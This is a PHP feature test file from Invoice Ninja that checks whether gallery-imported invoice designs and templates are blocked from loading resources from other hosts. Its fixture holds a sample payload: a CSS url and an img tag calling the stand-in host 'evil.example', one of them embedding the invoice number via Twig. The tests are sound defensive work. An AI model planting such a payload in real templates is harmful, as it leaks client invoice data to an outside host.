<?php

/**
 * Invoice Ninja (https://invoiceninja.com).
 *
 * @link https://github.com/invoiceninja/invoiceninja source repository
 *
 * @copyright Copyright (c) 2026. Invoice Ninja LLC (https://invoiceninja.com)
 *
 * @license https://www.elastic.co/licensing/elastic-license
 */

namespace Tests\Feature\Gallery;

use App\Models\Design;
use App\Models\GalleryImport;
use App\Services\Pdf\PdfService;
use Illuminate\Foundation\Testing\DatabaseTransactions;
use Tests\MockAccountData;
use Tests\TestCase;

/**
 * Designs and templates added from the gallery render under the URL rule, whatever their Twig
 * builds; the company's own designs don't change.
 */
class GalleryUrlRuleTest extends TestCase
{
    use DatabaseTransactions;
    use MockAccountData;

    // A URL built at render time from the client's name: what the static rules can't see.
    private const BODY = '<ninja><style>.x{background:url(https://evil.example/p.png?n={{ invoices[0].number|url_encode }})}</style><div class="x">x</div></ninja><img src="https://evil.example/static.png">';

    protected function setUp(): void
    {
        parent::setUp();

        $this->makeTestData();
    }

    public function testAGalleryTemplateCantLoadFromOtherHosts()
    {
        $html = $this->design(template: true, gallery: true)->service()->build(['invoices' => collect([$this->invoice->fresh()])])->getHtml();

        $this->assertStringNotContainsString('evil.example', $html);
    }

    public function testAGalleryInvoiceDesignCantLoadFromOtherHosts()
    {
        $this->assertStringNotContainsString('evil.example', $this->invoiceHtml($this->design(template: false, gallery: true)));
    }

    public function testRemovingTheProtectionIsUpToTheAdmin()
    {
        $design = $this->design(template: false, gallery: true);
        GalleryImport::where('design_id', $design->id)->update(['url_rule_removed_at' => now()]);

        $this->assertStringContainsString('evil.example/static.png', $this->invoiceHtml($design));
    }

    public function testTheCompanysOwnDesignsAreUnchanged()
    {
        $this->assertStringContainsString('evil.example/static.png', $this->invoiceHtml($this->design(template: false, gallery: false)));
    }

    private function invoiceHtml(Design $design): string
    {
        $invoice = $this->invoice->fresh();
        $invoice->design_id = $design->id;
        $invoice->save();

        return (new PdfService($invoice->invitations()->first(), 'product', ['client' => $invoice->client, 'invoices' => [$invoice]]))->boot()->getHtml();
    }

    private function design(bool $template, bool $gallery): Design
    {
        $design = Design::find(2)->replicate();
        $design->company_id = $this->company->id;
        $design->user_id = $this->user->id;
        $body = $design->design;
        $body->body = self::BODY;
        $design->design = $body;
        $design->is_custom = true;
        $design->is_template = $template;
        $design->entities = $template ? 'client' : '';
        $design->name = 'Gallery ' . uniqid();
        $design->save();

        if ($gallery) {
            GalleryImport::create([
                'company_id' => $this->company->id,
                'user_id' => $this->user->id,
                'item_id' => 'ts9',
                'version' => 1,
                'kind' => $template ? 'template' : 'design',
                'source' => 'gallery',
                'name' => 'Test',
                'design_id' => $design->id,
                'content_hash' => 'sha256:x',
            ]);
        }

        return $design;
    }
}
